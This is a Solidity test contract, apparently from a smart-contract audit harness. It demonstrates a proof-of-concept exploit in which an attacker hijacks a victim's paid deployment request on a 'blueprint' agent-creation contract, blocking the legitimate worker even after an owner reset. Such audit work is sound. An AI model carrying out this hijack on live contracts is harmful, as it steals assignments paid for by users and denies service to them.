// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    uint256 constant VICTIM1_PK = 0xB0B1;
    uint256 constant VICTIM2_PK = 0xB0B2;
    uint256 constant ATTACKER_PK = 0xA11CE;
    uint256 constant WORKER_PK = 0xC0FFEE;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createPaidRequest(uint256 pk, bytes32 pid, string memory proposal)
        private
        returns (bytes32 requestID, address victim)
    {
        victim = vm.addr(pk);
        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            proposal,
            address(0),
            "app.crestal.network",
            address(mockToken)
        );

        requestID = blueprint.getLatestDeploymentRequestID(victim);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim1 = vm.addr(VICTIM1_PK);
        address victim2 = vm.addr(VICTIM2_PK);
        address attacker = vm.addr(ATTACKER_PK);
        address legitWorker = vm.addr(WORKER_PK);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        (bytes32 req1,) = _createPaidRequest(VICTIM1_PK, pid1, "proposal-1");
        (bytes32 req2,) = _createPaidRequest(VICTIM2_PK, pid2, "proposal-2");

        bytes4 submitSel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        // Legitimate worker can claim a fresh request before the attack.
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerSubmit",
            address(blueprint),
            abi.encodeWithSelector(submitSel, pid1, req1)
        );
        assertTrue(okBefore, "legitimate pre-attack claim failed");

        // Attacker hijacks the second paid request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Owner attempts recovery; this only resets NFT/whitelist state.
        blueprint.resetAgentCreationStatus(victim2, 0);

        // Fresh legitimate worker claim on the hijacked request must now revert.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerSubmit",
            address(blueprint),
            abi.encodeWithSelector(submitSel, pid2, req2)
        );
        assertFalse(okAfter, "legitimate post-attack claim unexpectedly succeeded");

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker did not retain worker assignment");
    }
}
